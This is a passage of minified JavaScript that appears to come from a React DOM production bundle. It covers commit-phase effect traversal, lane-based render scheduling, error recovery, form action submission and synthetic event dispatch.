dr(x,e,t,a){var l=e.flags;switch(e.tag){case 0:case 11:case 15:Ex(x,e,t,a),l&2048&&_a(9,e);break;case 1:Ex(x,e,t,a);break;case 3:Ex(x,e,t,a),l&2048&&(x=null,e.alternate!==null&&(x=e.alternate.memoizedState.cache),e=e.memoizedState.cache,e!==x&&(e.refCount++,x!=null&&Ma(x)));break;case 12:if(l&2048){Ex(x,e,t,a),x=e.stateNode;try{var n=e.memoizedProps,o=n.id,c=n.onPostCommit;typeof c=="function"&&c(o,e.alternate===null?"mount":"update",x.passiveEffectDuration,-0)}catch(i){W(e,e.return,i)}}else Ex(x,e,t,a);break;case 31:Ex(x,e,t,a);break;case 13:Ex(x,e,t,a);break;case 23:break;case 22:n=e.stateNode,o=e.alternate,e.memoizedState!==null?n._visibility&2?Ex(x,e,t,a):ca(x,e):n._visibility&2?Ex(x,e,t,a):(n._visibility|=2,Ve(x,e,t,a,(e.subtreeFlags&10256)!==0||!1)),l&2048&&Xo(o,e);break;case 24:Ex(x,e,t,a),l&2048&&Vo(e.alternate,e);break;default:Ex(x,e,t,a)}}function Ve(x,e,t,a,l){for(l=l&&((e.subtreeFlags&10256)!==0||!1),e=e.child;e!==null;){var n=x,o=e,c=t,i=a,r=o.flags;switch(o.tag){case 0:case 11:case 15:Ve(n,o,c,i,l),_a(8,o);break;case 23:break;case 22:var d=o.stateNode;o.memoizedState!==null?d._visibility&2?Ve(n,o,c,i,l):ca(n,o):(d._visibility|=2,Ve(n,o,c,i,l)),l&&r&2048&&Xo(o.alternate,o);break;case 24:Ve(n,o,c,i,l),l&&r&2048&&Vo(o.alternate,o);break;default:Ve(n,o,c,i,l)}e=e.sibling}}function ca(x,e){if(e.subtreeFlags&10256)for(e=e.child;e!==null;){var t=x,a=e,l=a.flags;switch(a.tag){case 22:ca(t,a),l&2048&&Xo(a.alternate,a);break;case 24:ca(t,a),l&2048&&Vo(a.alternate,a);break;default:ca(t,a)}e=e.sibling}}var $t=8192;function Xe(x,e,t){if(x.subtreeFlags&$t)for(x=x.child;x!==null;)Cr(x,e,t),x=x.sibling}function Cr(x,e,t){switch(x.tag){case 26:Xe(x,e,t),x.flags&$t&&x.memoizedState!==null&&C5(t,sx,x.memoizedState,x.memoizedProps);break;case 5:Xe(x,e,t);break;case 3:case 4:var a=sx;sx=Kl(x.stateNode.containerInfo),Xe(x,e,t),sx=a;break;case 22:x.memoizedState===null&&(a=x.alternate,a!==null&&a.memoizedState!==null?(a=$t,$t=16777216,Xe(x,e,t),$t=a):Xe(x,e,t));break;default:Xe(x,e,t)}}function Ar(x){var e=x.alternate;if(e!==null&&(x=e.child,x!==null)){e.child=null;do e=x.sibling,x.sibling=null,x=e;while(x!==null)}}function qt(x){var e=x.deletions;if((x.flags&16)!==0){if(e!==null)for(var t=0;t<e.length;t++){var a=e[t];h0=a,mr(a,x)}Ar(x)}if(x.subtreeFlags&10256)for(x=x.child;x!==null;)Dr(x),x=x.sibling}function Dr(x){switch(x.tag){case 0:case 11:case 15:qt(x),x.flags&2048&&Be(9,x,x.return);break;case 3:qt(x);break;case 12:qt(x);break;case 22:var e=x.stateNode;x.memoizedState!==null&&e._visibility&2&&(x.return===null||x.return.tag!==13)?(e._visibility&=-3,Fl(x)):qt(x);break;default:qt(x)}}function Fl(x){var e=x.deletions;if((x.flags&16)!==0){if(e!==null)for(var t=0;t<e.length;t++){var a=e[t];h0=a,mr(a,x)}Ar(x)}for(x=x.child;x!==null;){switch(e=x,e.tag){case 0:case 11:case 15:Be(8,e,e.return),Fl(e);break;case 22:t=e.stateNode,t._visibility&2&&(t._visibility&=-3,Fl(e));break;default:Fl(e)}x=x.sibling}}function mr(x,e){for(;h0!==null;){var t=h0;switch(t.tag){case 0:case 11:case 15:Be(8,t,e);break;case 23:case 22:if(t.memoizedState!==null&&t.memoizedState.cachePool!==null){var a=t.memoizedState.cachePool.pool;a!=null&&a.refCount++}break;case 24:Ma(t.memoizedState.cache)}if(a=t.child,a!==null)a.return=t,h0=a;else x:for(t=x;h0!==null;){a=h0;var l=a.sibling,n=a.return;if(ur(a),a===t){h0=null;break x}if(l!==null){l.return=n,h0=l;break x}h0=n}}}var _6={getCacheForType:function(x){var e=S0(C0),t=e.data.get(x);return t===void 0&&(t=x(),e.data.set(x,t)),t},cacheSignal:function(){return S0(C0).controller.signal}},U6=typeof WeakMap=="function"?WeakMap:Map,K=0,e0=null,P=null,q=0,$=0,Y0=null,xe=!1,Tt=!1,Zo=!1,jx=0,E0=0,de=0,ke=0,Ko=0,Q0=0,Ft=0,ia=null,L0=null,V9=!1,sn=0,Fr=0,Yl=1/0,Pl=null,ce=null,m0=0,ie=null,ht=null,Nx=0,Z9=0,K9=null,hr=null,ua=0,J9=null;function K0(){return(K&2)!==0&&q!==0?q&-q:L.T!==null?$o():wi()}function vr(){if(Q0===0)if((q&536870912)===0||X){var x=Za;Za<<=1,(Za&3932160)===0&&(Za=262144),Q0=x}else Q0=536870912;return x=$0.current,x!==null&&(x.flags|=32),Q0}function H0(x,e,t){(x===e0&&($===2||$===9)||x.cancelPendingCommit!==null)&&(vt(x,0),ee(x,q,Q0,!1)),ka(x,t),((K&2)===0||x!==e0)&&(x===e0&&((K&2)===0&&(ke|=t),E0===4&&ee(x,q,Q0,!1)),vx(x))}function yr(x,e,t){if((K&6)!==0)throw Error(b(327));var a=!t&&(e&127)===0&&(e&x.expiredLanes)===0||Sa(x,e),l=a?R6(x,e):o9(x,e,!0),n=a;do{if(l===0){Tt&&!a&&ee(x,e,0,!1);break}else{if(t=x.current.alternate,n&&!O6(t)){l=o9(x,e,!1),n=!1;continue}if(l===2){if(n=e,x.errorRecoveryDisabledLanes&n)var o=0;else o=x.pendingLanes&-536870913,o=o!==0?o:o&536870912?536870912:0;if(o!==0){e=o;x:{var c=x;l=ia;var i=c.current.memoizedState.isDehydrated;if(i&&(vt(c,o).flags|=256),o=o9(c,o,!1),o!==2){if(Zo&&!i){c.errorRecoveryDisabledLanes|=n,ke|=n,l=4;break x}n=L0,L0=l,n!==null&&(L0===null?L0=n:L0.push.apply(L0,n))}l=o}if(n=!1,l!==2)continue}}if(l===1){vt(x,0),ee(x,e,0,!0);break}x:{switch(a=x,n=l,n){case 0:case 1:throw Error(b(345));case 4:if((e&4194048)!==e)break;case 6:ee(a,e,Q0,!xe);break x;case 2:L0=null;break;case 3:case 5:break;default:throw Error(b(329))}if((e&62914560)===e&&(l=sn+300-X0(),10<l)){if(ee(a,e,Q0,!xe),xn(a,0,!0)!==0)break x;Nx=e,a.timeoutHandle=Pr(j8.bind(null,a,t,L0,Pl,V9,e,Q0,ke,Ft,xe,n,"Throttled",-0,0),l);break x}j8(a,t,L0,Pl,V9,e,Q0,ke,Ft,xe,n,null,-0,0)}}break}while(!0);vx(x)}function j8(x,e,t,a,l,n,o,c,i,r,d,C,f,A){if(x.timeoutHandle=-1,C=e.subtreeFlags,C&8192||(C&16785408)===16785408){C={stylesheets:null,count:0,imgCount:0,imgBytes:0,suspenseyImages:[],waitingForImages:!0,waitingForViewTransition:!1,unsuspend:zx},Cr(e,n,C);var m=(n&62914560)===n?sn-X0():(n&4194048)===n?Fr-X0():0;if(m=A5(C,m),m!==null){Nx=n,x.cancelPendingCommit=m(P8.bind(null,x,e,n,t,a,l,o,c,i,d,C,null,f,A)),ee(x,n,o,!r);return}}P8(x,e,n,t,a,l,o,c,i)}function O6(x){for(var e=x;;){var t=e.tag;if((t===0||t===11||t===15)&&e.flags&16384&&(t=e.updateQueue,t!==null&&(t=t.stores,t!==null)))for(var a=0;a<t.length;a++){var l=t[a],n=l.getSnapshot;l=l.value;try{if(!J0(n(),l))return!1}catch{return!1}}if(t=e.child,e.subtreeFlags&16384&&t!==null)t.return=e,e=t;else{if(e===x)break;for(;e.sibling===null;){if(e.return===null||e.return===x)return!0;e=e.return}e.sibling.return=e.return,e=e.sibling}}return!0}function ee(x,e,t,a){e&=~Ko,e&=~ke,x.suspendedLanes|=e,x.pingedLanes&=~e,a&&(x.warmLanes|=e),a=x.expirationTimes;for(var l=e;0<l;){var n=31-Z0(l),o=1<<n;a[n]=-1,l&=~o}t!==0&&Si(x,t,e)}function fn(){return(K&6)===0?(Ua(0,!1),!1):!0}function Jo(){if(P!==null){if($===0)var x=P.return;else x=P,_x=Le=null,Oo(x),Et=null,Aa=0,x=P;for(;x!==null;)tr(x.alternate,x),x=x.return;P=null}}function vt(x,e){var t=x.timeoutHandle;t!==-1&&(x.timeoutHandle=-1,I6(t)),t=x.cancelPendingCommit,t!==null&&(x.cancelPendingCommit=null,t()),Nx=0,Jo(),e0=x,P=t=Ux(x.current,null),q=e,$=0,Y0=null,xe=!1,Tt=Sa(x,e),Zo=!1,Ft=Q0=Ko=ke=de=E0=0,L0=ia=null,V9=!1,(e&8)!==0&&(e|=e&32);var a=x.entangledLanes;if(a!==0)for(x=x.entanglements,a&=e;0<a;){var l=31-Z0(a),n=1<<l;e|=x[l],a&=~n}return jx=e,ln(),t}function gr(x,e){j=null,L.H=ma,e===kt||e===on?(e=m8(),$=3):e===ko?(e=m8(),$=4):$=e===qo?8:e!==null&&typeof e=="object"&&typeof e.then=="function"?6:1,Y0=e,P===null&&(E0=1,Hl(x,nx(e,x.current)))}function pr(){var x=$0.current;return x===null?!0:(q&4194048)===q?cx===null:(q&62914560)===q||(q&536870912)!==0?x===cx:!1}function br(){var x=L.H;return L.H=ma,x===null?ma:x}function Sr(){var x=L.A;return L.A=_6,x}function ql(){E0=4,xe||(q&4194048)!==q&&$0.current!==null||(Tt=!0),(de&134217727)===0&&(ke&134217727)===0||e0===null||ee(e0,q,Q0,!1)}function o9(x,e,t){var a=K;K|=2;var l=br(),n=Sr();(e0!==x||q!==e)&&(Pl=null,vt(x,e)),e=!1;var o=E0;x:do try{if($!==0&&P!==null){var c=P,i=Y0;switch($){case 8:Jo(),o=6;break x;case 3:case 2:case 9:case 6:$0.current===null&&(e=!0);var r=$;if($=0,Y0=null,ot(x,c,i,r),t&&Tt){o=0;break x}break;default:r=$,$=0,Y0=null,ot(x,c,i,r)}}N6(),o=E0;break}catch(d){gr(x,d)}while(!0);return e&&x.shellSuspendCounter++,_x=Le=null,K=a,L.H=l,L.A=n,P===null&&(e0=null,q=0,ln()),o}function N6(){for(;P!==null;)kr(P)}function R6(x,e){var t=K;K|=2;var a=br(),l=Sr();e0!==x||q!==e?(Pl=null,Yl=X0()+500,vt(x,e)):Tt=Sa(x,e);x:do try{if($!==0&&P!==null){e=P;var n=Y0;e:switch($){case 1:$=0,Y0=null,ot(x,e,n,1);break;case 2:case 9:if(D8(n)){$=0,Y0=null,Y8(e);break}e=function(){$!==2&&$!==9||e0!==x||($=7),vx(x)},n.then(e,e);break x;case 3:$=7;break x;case 4:$=5;break x;case 7:D8(n)?($=0,Y0=null,Y8(e)):($=0,Y0=null,ot(x,e,n,7));break;case 5:var o=null;switch(P.tag){case 26:o=P.memoizedState;case 5:case 27:var c=P;if(o?Zr(o):c.stateNode.complete){$=0,Y0=null;var i=c.sibling;if(i!==null)P=i;else{var r=c.return;r!==null?(P=r,Bn(r)):P=null}break e}}$=0,Y0=null,ot(x,e,n,5);break;case 6:$=0,Y0=null,ot(x,e,n,6);break;case 8:Jo(),E0=6;break x;default:throw Error(b(462))}}L6();break}catch(d){gr(x,d)}while(!0);return _x=Le=null,L.H=a,L.A=l,K=t,P!==null?0:(e0=null,q=0,ln(),E0)}function L6(){for(;P!==null&&!cs();)kr(P)}function kr(x){var e=er(x.alternate,x,jx);x.memoizedProps=x.pendingProps,e===null?Bn(x):P=e}function Y8(x){var e=x,t=e.alternate;switch(e.tag){case 15:case 0:e=O8(t,e,e.pendingProps,e.type,void 0,q);break;case 11:e=O8(t,e,e.pendingProps,e.type.render,e.ref,q);break;case 5:Oo(e);default:tr(t,e),e=P=tu(e,jx),e=er(t,e,jx)}x.memoizedProps=x.pendingProps,e===null?Bn(x):P=e}function ot(x,e,t,a){_x=Le=null,Oo(e),Et=null,Aa=0;var l=e.return;try{if(b6(x,l,e,t,q)){E0=1,Hl(x,nx(t,x.current)),P=null;return}}catch(n){if(l!==null)throw P=l,n;E0=1,Hl(x,nx(t,x.current)),P=null;return}e.flags&32768?(X||a===1?x=!0:Tt||(q&536870912)!==0?x=!1:(xe=x=!0,(a===2||a===9||a===3||a===6)&&(a=$0.current,a!==null&&a.tag===13&&(a.flags|=16384))),Tr(e,x)):Bn(e)}function Bn(x){var e=x;do{if((e.flags&32768)!==0){Tr(e,xe);return}x=e.return;var t=T6(e.alternate,e,jx);if(t!==null){P=t;return}if(e=e.sibling,e!==null){P=e;return}P=e=x}while(e!==null);E0===0&&(E0=5)}function Tr(x,e){do{var t=w6(x.alternate,x);if(t!==null){t.flags&=32767,P=t;return}if(t=x.return,t!==null&&(t.flags|=32768,t.subtreeFlags=0,t.deletions=null),!e&&(x=x.sibling,x!==null)){P=x;return}P=x=t}while(x!==null);E0=6,P=null}function P8(x,e,t,a,l,n,o,c,i){x.cancelPendingCommit=null;do dn();while(m0!==0);if((K&6)!==0)throw Error(b(327));if(e!==null){if(e===x.current)throw Error(b(177));if(n=e.lanes|e.childLanes,n|=ho,As(x,t,n,o,c,i),x===e0&&(P=e0=null,q=0),ht=e,ie=x,Nx=t,Z9=n,K9=l,hr=a,(e.subtreeFlags&10256)!==0||(e.flags&10256)!==0?(x.callbackNode=null,x.callbackPriority=0,Y6(kl,function(){return Ur(),null})):(x.callbackNode=null,x.callbackPriority=0),a=(e.flags&13878)!==0,(e.subtreeFlags&13878)!==0||a){a=L.T,L.T=null,l=J.p,J.p=2,o=K,K|=4;try{M6(x,e,t)}finally{K=o,J.p=l,L.T=a}}m0=1,wr(),Mr(),zr()}}function wr(){if(m0===1){m0=0;var x=ie,e=ht,t=(e.flags&13878)!==0;if((e.subtreeFlags&13878)!==0||t){t=L.T,L.T=null;var a=J.p;J.p=2;var l=K;K|=4;try{fr(e,x);var n=xo,o=Zi(x.containerInfo),c=n.focusedElem,i=n.selectionRange;if(o!==c&&c&&c.ownerDocument&&Vi(c.ownerDocument.documentElement,c)){if(i!==null&&Fo(c)){var r=i.start,d=i.end;if(d===void 0&&(d=r),"selectionStart"in c)c.selectionStart=r,c.selectionEnd=Math.min(d,c.value.length);else{var C=c.ownerDocument||document,f=C&&C.defaultView||window;if(f.getSelection){var A=f.getSelection(),m=c.textContent.length,h=Math.min(i.start,m),v=i.end===void 0?h:Math.min(i.end,m);!A.extend&&h>v&&(o=v,v=h,h=o);var s=E8(c,h),u=E8(c,v);if(s&&u&&(A.rangeCount!==1||A.anchorNode!==s.node||A.anchorOffset!==s.offset||A.focusNode!==u.node||A.focusOffset!==u.offset)){var E=C.createRange();E.setStart(s.node,s.offset),A.removeAllRanges(),h>v?(A.addRange(E),A.extend(u.node,u.offset)):(E.setEnd(u.node,u.offset),A.addRange(E))}}}}for(C=[],A=c;A=A.parentNode;)A.nodeType===1&&C.push({element:A,left:A.scrollLeft,top:A.scrollTop});for(typeof c.focus=="function"&&c.focus(),c=0;c<C.length;c++){var B=C[c];B.element.scrollLeft=B.left,B.element.scrollTop=B.top}}Wl=!!I9,xo=I9=null}finally{K=l,J.p=a,L.T=t}}x.current=e,m0=2}}function Mr(){if(m0===2){m0=0;var x=ie,e=ht,t=(e.flags&8772)!==0;if((e.subtreeFlags&8772)!==0||t){t=L.T,L.T=null;var a=J.p;J.p=2;var l=K;K|=4;try{ir(x,e.alternate,e)}finally{K=l,J.p=a,L.T=t}}m0=3}}function zr(){if(m0===4||m0===3){m0=0,is();var x=ie,e=ht,t=Nx,a=hr;(e.subtreeFlags&10256)!==0||(e.flags&10256)!==0?m0=5:(m0=0,ht=ie=null,_r(x,x.pendingLanes));var l=x.pendingLanes;if(l===0&&(ce=null),so(t),e=e.stateNode,V0&&typeof V0.onCommitFiberRoot=="function")try{V0.onCommitFiberRoot(ba,e,void 0,(e.current.flags&128)===128)}catch{}if(a!==null){e=L.T,l=J.p,J.p=2,L.T=null;try{for(var n=x.onRecoverableError,o=0;o<a.length;o++){var c=a[o];n(c.value,{componentStack:c.stack})}}finally{L.T=e,J.p=l}}(Nx&3)!==0&&dn(),vx(x),l=x.pendingLanes,(t&261930)!==0&&(l&42)!==0?x===J9?ua++:(ua=0,J9=x):ua=0,Ua(0,!1)}}function _r(x,e){(x.pooledCacheLanes&=e)===0&&(e=x.pooledCache,e!=null&&(x.pooledCache=null,Ma(e)))}function dn(){return wr(),Mr(),zr(),Ur()}function Ur(){if(m0!==5)return!1;var x=ie,e=Z9;Z9=0;var t=so(Nx),a=L.T,l=J.p;try{J.p=32>t?32:t,L.T=null,t=K9,K9=null;var n=ie,o=Nx;if(m0=0,ht=ie=null,Nx=0,(K&6)!==0)throw Error(b(331));var c=K;if(K|=4,Dr(n.current),dr(n,n.current,o,t),K=c,Ua(0,!1),V0&&typeof V0.onPostCommitFiberRoot=="function")try{V0.onPostCommitFiberRoot(ba,n)}catch{}return!0}finally{J.p=l,L.T=a,_r(x,e)}}function q8(x,e,t){e=nx(t,e),e=P9(x.stateNode,e,2),x=oe(x,e,2),x!==null&&(ka(x,2),vx(x))}function W(x,e,t){if(x.tag===3)q8(x,x,t);else for(;e!==null;){if(e.tag===3){q8(e,x,t);break}else if(e.tag===1){var a=e.stateNode;if(typeof e.type.getDerivedStateFromError=="function"||typeof a.componentDidCatch=="function"&&(ce===null||!ce.has(a))){x=nx(t,x),t=Ku(2),a=oe(e,t,2),a!==null&&(Ju(t,a,e,x),ka(a,2),vx(a));break}}e=e.return}}function c9(x,e,t){var a=x.pingCache;if(a===null){a=x.pingCache=new U6;var l=new Set;a.set(e,l)}else l=a.get(e),l===void 0&&(l=new Set,a.set(e,l));l.has(t)||(Zo=!0,l.add(t),x=H6.bind(null,x,e,t),e.then(x,x))}function H6(x,e,t){var a=x.pingCache;a!==null&&a.delete(e),x.pingedLanes|=x.suspendedLanes&t,x.warmLanes&=~t,e0===x&&(q&t)===t&&(E0===4||E0===3&&(q&62914560)===q&&300>X0()-sn?(K&2)===0&&vt(x,0):Ko|=t,Ft===q&&(Ft=0)),vx(x)}function Or(x,e){e===0&&(e=bi()),x=Re(x,e),x!==null&&(ka(x,e),vx(x))}function G6(x){var e=x.memoizedState,t=0;e!==null&&(t=e.retryLane),Or(x,t)}function j6(x,e){var t=0;switch(x.tag){case 31:case 13:var a=x.stateNode,l=x.memoizedState;l!==null&&(t=l.retryLane);break;case 19:a=x.stateNode;break;case 22:a=x.stateNode._retryCache;break;default:throw Error(b(314))}a!==null&&a.delete(e),Or(x,t)}function Y6(x,e){return ro(x,e)}var Ql=null,Ze=null,$9=!1,Xl=!1,i9=!1,te=0;function vx(x){x!==Ze&&x.next===null&&(Ze===null?Ql=Ze=x:Ze=Ze.next=x),Xl=!0,$9||($9=!0,q6())}function Ua(x,e){if(!i9&&Xl){i9=!0;do for(var t=!1,a=Ql;a!==null;){if(!e)if(x!==0){var l=a.pendingLanes;if(l===0)var n=0;else{var o=a.suspendedLanes,c=a.pingedLanes;n=(1<<31-Z0(42|x)+1)-1,n&=l&~(o&~c),n=n&201326741?n&201326741|1:n?n|2:0}n!==0&&(t=!0,Q8(a,n))}else n=q,n=xn(a,a===e0?n:0,a.cancelPendingCommit!==null||a.timeoutHandle!==-1),(n&3)===0||Sa(a,n)||(t=!0,Q8(a,n));a=a.next}while(t);i9=!1}}function P6(){Nr()}function Nr(){Xl=$9=!1;var x=0;te!==0&&W6()&&(x=te);for(var e=X0(),t=null,a=Ql;a!==null;){var l=a.next,n=Rr(a,e);n===0?(a.next=null,t===null?Ql=l:t.next=l,l===null&&(Ze=t)):(t=a,(x!==0||(n&3)!==0)&&(Xl=!0)),a=l}m0!==0&&m0!==5||Ua(x,!1),te!==0&&(te=0)}function Rr(x,e){for(var t=x.suspendedLanes,a=x.pingedLanes,l=x.expirationTimes,n=x.pendingLanes&-62914561;0<n;){var o=31-Z0(n),c=1<<o,i=l[o];i===-1?((c&t)===0||(c&a)!==0)&&(l[o]=Cs(c,e)):i<=e&&(x.expiredLanes|=c),n&=~c}if(e=e0,t=q,t=xn(x,x===e?t:0,x.cancelPendingCommit!==null||x.timeoutHandle!==-1),a=x.callbackNode,t===0||x===e&&($===2||$===9)||x.cancelPendingCommit!==null)return a!==null&&a!==null&&Rn(a),x.callbackNode=null,x.callbackPriority=0;if((t&3)===0||Sa(x,t)){if(e=t&-t,e===x.callbackPriority)return e;switch(a!==null&&Rn(a),so(t)){case 2:case 8:t=gi;break;case 32:t=kl;break;case 268435456:t=pi;break;default:t=kl}return a=Lr.bind(null,x),t=ro(t,a),x.callbackPriority=e,x.callbackNode=t,e}return a!==null&&a!==null&&Rn(a),x.callbackPriority=2,x.callbackNode=null,2}function Lr(x,e){if(m0!==0&&m0!==5)return x.callbackNode=null,x.callbackPriority=0,null;var t=x.callbackNode;if(dn()&&x.callbackNode!==t)return null;var a=q;return a=xn(x,x===e0?a:0,x.cancelPendingCommit!==null||x.timeoutHandle!==-1),a===0?null:(yr(x,a,e),Rr(x,X0()),x.callbackNode!=null&&x.callbackNode===t?Lr.bind(null,x):null)}function Q8(x,e){if(dn())return null;yr(x,e,!0)}function q6(){x5(function(){(K&6)!==0?ro(yi,P6):Nr()})}function $o(){if(te===0){var x=At;x===0&&(x=Va,Va<<=1,(Va&261888)===0&&(Va=256)),te=x}return te}function X8(x){return x==null||typeof x=="symbol"||typeof x=="boolean"?null:typeof x=="function"?x:El(""+x)}function V8(x,e){var t=e.ownerDocument.createElement("input");return t.name=e.name,t.value=e.value,x.id&&t.setAttribute("form",x.id),e.parentNode.insertBefore(t,e),x=new FormData(x),t.parentNode.removeChild(t),x}function Q6(x,e,t,a,l){if(e==="submit"&&t&&t.stateNode===l){var n=X8((l[G0]||null).action),o=a.submitter;o&&(e=(e=o[G0]||null)?X8(e.formAction):o.getAttribute("formAction"),e!==null&&(n=e,o=null));var c=new en("action","action",null,a,l);x.push({event:c,listeners:[{instance:null,listener:function(){if(a.defaultPrevented){if(te!==0){var i=o?V8(l,o):new FormData(l);j9(t,{pending:!0,data:i,method:l.method,action:n},null,i)}}else typeof n=="function"&&(c.preventDefault(),i=o?V8(l,o):new FormData(l),j9(t,{pending:!0,data:i,method:l.method,action:n},n,i))},currentTarget:l}]})}}for(nl=0;nl<T9.length;nl++)ol=T9[nl],Z8=ol.toLowerCase(),K8=ol[0].toUpperCase()+ol.slice(1),fx(Z8,"on"+K8);var ol,Z8,K8,nl;fx(Ji,"onAnimationEnd");fx($i,"onAnimationIteration");fx(Wi,"onAnimationStart");fx("dblclick","onDoubleClick");fx("focusin","onFocus");fx("focusout","onBlur");fx(u6,"onTransitionRun");fx(r6,"onTransitionStart");fx(E6,"onTransitionCancel");fx(Ii,"onTransitionEnd");dt("onMouseEnter",["mouseout","mouseover"]);dt("onMouseLeave",["mouseout","mouseover"]);dt("onPointerEnter",["pointerout","pointerover"]);dt("onPointerLeave",["pointerout","pointerover"]);Ue("onChange","change click focusin focusout input keydown keyup selectionchange".split(" "));Ue("onSelect","focusout contextmenu dragend focusin keydown keyup mousedown mouseup selectionchange".split(" "));Ue("onBeforeInput",["compositionend","keypress","textInput","paste"]);Ue("onCompositionEnd","compositionend focusout keydown keypress keyup mousedown".split(" "));Ue("onCompositionStart","compositionstart focusout keydown keypress keyup mousedown".split(" "));Ue("onCompositionUpdate","compositionupdate focusout keydown keypress keyup mousedown".split(" "));var Fa="abort canplay canplaythrough durationchange emptied encrypted ended error loadeddata loadedmetadata loadstart pause play playing progress ratechange resize seeked seeking stalled suspend timeupdate volumechange waiting".split(" "),X6=new Set("beforetoggle cancel close invalid load scroll scrollend toggle".split(" ").concat(Fa));function Hr(x,e){e=(e&4)!==0;for(var t=0;t<x.length;t++){var a=x[t],l=a.event;a=a.listeners;x:{var n=void 0;if(e)for(var o=a.length-1;0<=o;o--){var c=a[o],i=c.instance,r=c.currentTarget;if(c=c.listener,i!==n&&l.isPropagationStopped())break x;n=c,l.currentTarget=r;try{n(l)}catch(d){wl(d)}l.currentTarget=null,n=i}else for(o=0;o<a.length;o++){if(c=a[o],i=c.instance,r=c.currentTarget,c=c.listener,i!==n&&l.isPropagationStopped())break x;n=c,l.currentTarget=r;try{n(l)}catch(d){wl(d)}l.currentTarget=null,n=i}}}}function Y(x,e){var t=e[h9];t===void 0&&(t=e[h9]=new Set);var a=x+"__bubble";t.has(a)||(Gr(e,x,2,!1),t.add(a))}function u9(x,e,t){var a=0;e&&(a|=4),Gr(t,x,a,e)}var cl="_reactListening"+Math.random().toString(36).slice(2);function Wo(x){if(!x[cl]){x[cl]=!0,Mi.forEach(function(t){t!=="selectionchange"&&(X6.has(t)||u9(t,!1,x),u9(t,!0,x))});var e=x.nodeType===9?x:x.ownerDocument;e===null||e[cl]||(e[cl]=!0,u9("selectionchange",!1,e))}}function Gr(x,e,t,a){switch(Ir(e)){case 2:var l=F5;break;case 8:l=h5;break;default:l=tc}t=l.bind(null,e,t,x),l=void 0,!b9||e!=="touchstart"&&e!=="touchmove"&&e!=="wheel"||(l=!0),a?l!==void 0?x.addEventListener(e,t,{capture:!0,passive:l}):x.addEventListener(e,t,!0):l!==void 0?x.addEventListener(e,t,{passive:l}):x.addEventListener(e,t,!1)}function r9(x,e,t,a,l){var n=a;if((e&1)===0&&(e&2)===0&&a!==null)x:for(;;){if(a===null)return;var o=a.tag;if(o===3||o===4){var c=a.stateNode.containerInfo;if(c===l)break;if(o===4)for(o=a.return;o!==null;){var i=o.tag;if((i===3||i===4)&&o.stateNode.containerInfo===l)return;o=o.return}for(;c!==null;){if(o=$e(c),o===null)return;if(i=o.tag,i===5||i===6||i===26||i===27){a=n=o;continue x}c=c.parentNode}}a=a.return}Hi(function(){var r=n,d=Co(t),C=[];x:{var f=xu.get(x);if(f!==void 0){var A=en,m=x;switch(x){case"keypress":if(fl(t)===0)break x;case"keydown":case"keyup":A=js;break;case"focusin":m="focus",A=Yn;break;case"focusout":m="blur",A=Yn;break;case"beforeblur":case"afterblur":A=Yn;break;case"click":if(t.button===2)break x;case"auxclick":case"dblclick":case"mousedown":case"mousemove":case"mouseup":case"mouseout":case"mouseover":case"contextmenu":A=t8;break;case"drag":case"dragend":case"dragenter":case"dragexit":case"dragleave":case"dragover":case"dragstart":case"drop":A=Ts;break;case"touchcancel":case"touchend":case"touchmove":case"touchstart":A=qs;break;case Ji:case $i:case Wi:A=zs;break;case Ii:A=Xs;break;case"scroll":case"scrollend":A=Ss;break;case"wheel":A=Zs;break;case"copy":case"cut":case"paste":A=Us;break;case"gotpointercapture":case"lostpointercapture":case"pointercancel":case"pointerdown":case"pointermove":case"pointerout":case"pointerover":case"pointerup":A=l8;break;case"toggle":case"beforetoggle":A=Js}var h=(e&4)!==0,v=!h&&(x==="scroll"||x==="scrollend"),s=h?f!==null?f+"Capture":null:f;h=[];for(var u=r,E;u!==null;){var B=u;if(E=B.stateNode,B=B.tag,B!==5&&B!==26&&B!==27||E===null||s===null||(B=sa(u,s),B!=null&&h.push(ha(u,B,E))),v)break;u=u.return}0<h.length&&(f=new A(f,m,null,t,d),C.push({event:f,listeners:h}))}}if((e&7)===0){x:{if(f=x==="mouseover"||x==="pointerover",A=x==="mouseout"||x==="pointerout",f&&t!==p9&&(m=t.relatedTarget||t.fromElement)&&($e(m)||m[pt]))break x;if((A||f)&&(f=d.window===d?d:(f=d.ownerDocument)?f.defaultView||f.parentWindow:window,A?(m=t.relatedTarget||t.toElement,A=r,m=m?$e(m):null,m!==null&&(v=pa(m),h=m.tag,m!==v||h!==5&&h!==27&&h!==6)&&(m=null)):(A=null,m=r),A!==m)){if(h=t8,B="onMouseLeave",s="onMouseEnter",u="mouse",(x==="pointerout"||x==="pointerover")&&(h=l8,B="onPointerLeave",s="onPointerEnter",u="pointer"),v=A==null?f:Kt(A),E=m==null?f:Kt(m),f=new h(B,u+"leave",A,t,d),f.target=v,f.relatedTarget=E,B=null,$e(d)===r&&(h=new h(s,u+"enter",m,t,d),h.target=E,h.relatedTarget=v,B=h),v=B,A&&m)e:{for(h=V6,s=A,u=m,E=0,B=s;B;B=h(B))E++;B=0;for(var D=u;D;D=h(D))B++;for(;0<E-B;)s=h(s),E--;for(;0<B-E;)u=h(u),B--;for(;E--;){if(s===u||u!==null&&s===u.alternate){h=s;break e}s=h(s),u=h(u)}h=null}else h=null;A!==null&&J8(C,f,A,h,!1),m!==null&&v!==null&&J8(C,v,m,h,!0)}}x:{if(f=r?Kt(r):window,A=f.nodeName&&f.nodeName.toLowerCase(),A==="select"||A==="input"&&f.type==="file")var y=i8;else if(c8(f))if(Qi)y=o6;else{y=l6;var F=a6}else A=f.nodeName,!A||A.toLowerCase()!=="input"||f.type!=="checkbox"&&f.type!=="radio"?r&&Bo(r.elementType)&&(y=i8):y=n6;if(y&&(y=y(x,r))){qi(C,y,t,d);break x}F&&F(x,f,r),x==="focusout"&&r&&f.type==="number"&&r.memoizedProps.value!=null&&g9(f,"number",f.value)}switch(F=r?Kt(r):window,x){case"focusin":(c8(F)||F.contentEditable==="true")&&(xt=F,S9=r,xa=null);break;case"focusout":xa=S9=xt=null;break;case"mousedown":k9=!0;break;case"contextmenu":case"mouseup":case"dragend":k9=!1,s8(C,t,d);break;case"selectionchange":if(i6)break;case"keydown":case"keyup":s8(C,t,d)}var g;if(mo)x:{switch(x){case"compositionstart":var p="onCompositionStart";break x;case"compositionend":p="onCompositionEnd";break x;case"compositionupdate":p="onCompositionUpdate";break x}p=void 0}else 